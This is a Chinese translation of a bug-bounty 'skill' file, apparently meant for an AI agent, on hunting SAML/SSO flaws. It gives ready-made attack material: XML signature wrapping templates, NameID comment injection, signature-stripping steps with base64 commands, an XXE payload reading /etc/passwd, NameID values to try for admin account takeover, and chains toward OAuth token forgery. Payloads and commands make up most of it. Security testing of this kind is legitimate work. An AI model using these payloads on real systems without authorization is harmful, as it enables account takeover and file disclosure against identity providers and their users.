---
name: hunt-saml
description: "Hunt SAML / SSO attacks. Patterns: XML Signature Wrapping (XSW) — modify Assertion while keeping Signature valid by relocating signed element, comment injection in NameID (admin@target.com<!--evil-->@attacker.com → some parsers see admin@target.com), signature stripping (remove Signature element entirely, server should reject but doesn't), key confusion (signed by attacker's IdP, accepted by SP), audience-restriction not validated, replay attack (same Assertion accepted twice within validity window). Tools: SAML Raider Burp extension, samlmagic, manual XML manipulation. Detection: any /saml endpoint, /Shibboleth.sso, /sso/saml/, Microsoft ADFS endpoints. Validate: account takeover via altered NameID, admin role injection via altered AttributeStatement. Use when hunting SSO flows, when SAML AssertionConsumerService is reachable, when chaining IdP-trust to SP-impersonation."
sources: cve_database, oasis_saml_spec, academic_research, public_research
report_count: 6
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-saml/SKILL.md](../../../../skills/hunt-saml/SKILL.md)

## 20. SAML / SSO 攻击

> SSO 漏洞经常给出 High–Critical 的报酬。XML 解析器以不一致著称。

### 攻击面

```bash
# Find SAML endpoints
cat recon/$TARGET/urls.txt | grep -iE "saml|sso|login.*redirect|oauth|idp|sp"
# Key endpoints: /saml/acs (assertion consumer service), /sso/saml, /auth/saml/callback
```

### 攻击 1：XML 签名包装（XSW）

```xml
<!-- BEFORE: valid assertion by user@company.com -->
<saml:Response>
  <saml:Assertion ID="legit">
    <NameID>user@company.com</NameID>
    <ds:Signature><!-- Valid, covers ID=legit --></ds:Signature>
  </saml:Assertion>
</saml:Response>

<!-- AFTER: inject evil assertion. Signature still validates (covers #legit).
     App processes the FIRST assertion found = evil. -->
<saml:Response>
  <saml:Assertion ID="evil">
    <NameID>admin@company.com</NameID>  <!-- Attacker-controlled -->
  </saml:Assertion>
  <saml:Assertion ID="legit">
    <NameID>user@company.com</NameID>
    <ds:Signature><!-- Valid --></ds:Signature>
  </saml:Assertion>
</saml:Response>
```

### 攻击 2：NameID 中的注释注入

```xml
<!-- Attacker registers/controls account: admin@company.com.evil.com -->
<NameID>admin@company.com<!---->.evil.com</NameID>
<!-- Signed canonical form (C14N without-comments strips the comment BEFORE
     digest): "admin@company.com.evil.com" — the value the signature covers. -->
<!-- App's XML processor also strips the comment but only reads the text node
     UP TO the comment boundary: "admin@company.com" — a DIFFERENT effective
     identity than was signed. The discrepancy is the bug. -->
<!-- Works when signer's C14N and app's text extraction disagree on comments.
     CVE-2017-11428 (Ruby-SAML / OneLogin), CVE-2016-5697. -->
```

### 攻击 3：签名剥离

```
1. Decode SAMLResponse: echo "BASE64" | base64 -d | xmllint --format - > saml.xml
2. Delete the entire <Signature> element
3. Change NameID to admin@company.com
4. Re-encode: base64 -w0 saml.xml  (POST binding = raw base64, NO compression; Redirect binding uses raw DEFLATE — not gzip)
5. Submit — if server doesn't verify signature presence = admin ATO
```

### 攻击 4：SAML 断言中的 XXE

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<saml:Assertion>
  <NameID>&xxe;</NameID>
</saml:Assertion>
```

### 攻击 5：NameID 操纵

```
Test these NameID values:
- admin@company.com (generic admin)
- administrator@company.com
- support@target.com
- Any email found in disclosed reports for this program
- ${7*7} (SSTI if NameID gets rendered in a template)
```

### 工具

```bash
# SAMLRaider (Burp extension) — automated XSW testing
# BApp Store → SAMLRaider → intercept SAMLResponse → SAML Raider tab

# Manual workflow:
echo "BASE64_SAML" | base64 -d > saml.xml
# Edit saml.xml
base64 -w0 saml.xml  # Re-encode
# URL-encode the result before sending as SAMLResponse parameter
```

### SAML 研判

```
XSW successful   = Critical (ATO any user)
Sig stripping    = Critical (ATO any user)
Comment injection = High (ATO admin)
XXE in assertion = High (file read / SSRF)
NameID manip     = Medium/High (depends on what NameID maps to)
```

---

## 相关技能与利用链

- **`hunt-ato`** — 缺少 audience-restriction 校验的 SAML XSW 是典型的 SP 冒充管理员利用链。利用链原语：XSW1 攻击把已签名断言移到次要位置 + 在主要位置注入 `NameID=admin@target.com` 的恶意断言 + SP 处理第一个断言（恶意断言）+ SP 不校验 `<AudienceRestriction>`，因此本为 IdP-A 准备的断言被 SP-B 接受 → 跨联邦租户边界的 admin ATO。
- **`hunt-auth-bypass`** — SAML 签名剥离是教科书的认证绕过模式；本技能提供 SAML 机制，hunt-auth-bypass 提供更广泛的绕过纪律。利用链原语：捕获有效 SAMLResponse → 用正则剥离整个 `<ds:Signature>` 元素 → 把 `<NameID>` 改为 admin → 重新 base64 编码 → POST 到 `/saml/acs` → SP 的 wantAssertionsSigned=false 静默接受 → 在没有任何密码学挑战的情况下签发管理员会话。
- **`hunt-oauth`** — 以 SAML 为前端的 OAuth 签发方会把断言级别的漏洞变成 token 级别的 ATO。利用链原语：SP 在 SAML 断言校验后签发 OAuth bearer token + XSW 把 NameID 改为 admin → SP 的 token 端点签发带有管理员声明的 OAuth token → 所有下游 OAuth 范围的 API（管理 API、计费 API、用户管理 API）都凭单个伪造断言授予管理员访问权限。
- **`hunt-xxe`** — SAML 断言本身就是 XML；断言解析器中的 XXE 是叠加在 XSW 之上的另一条链。利用链原语：SAML 解析器未设置 `disallow-doctype-decl` + 断言中包含 `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` + `<NameID>&xxe;</NameID>` → SP 渲染/记录 NameID → /etc/passwd 内容在错误响应或审计日志中泄露 → 在 SAML SP 基础设施上的文件读取原语。
- **`security-arsenal`** — 提取 SAML/XSW payload 目录（XSW1-XSW8 模板、针对 libxml/Xerces/MSXML 解析器差异的注释注入变体、带多个 Reference 元素的签名包装、攻击者 IdP 签名断言被轻信 SP 接受的密钥混淆 payload），以及“SAMLResponse 在错误端点被接受”但实际未通过校验的常被拒绝声明的列表。
- **`triage-validation`** — 在对一个仅修改非安全相关属性（显示名称、语言区域）而不改动 NameID、AuthnContext 或携带角色的 AttributeStatement 的 SAML“漏洞”声称 Critical 之前，先运行 Pre-Severity Gate。未跨越授权边界的理论性 XML 操纵是 Informational，而不是 Critical——改变认证决策的那一步才是闸门。
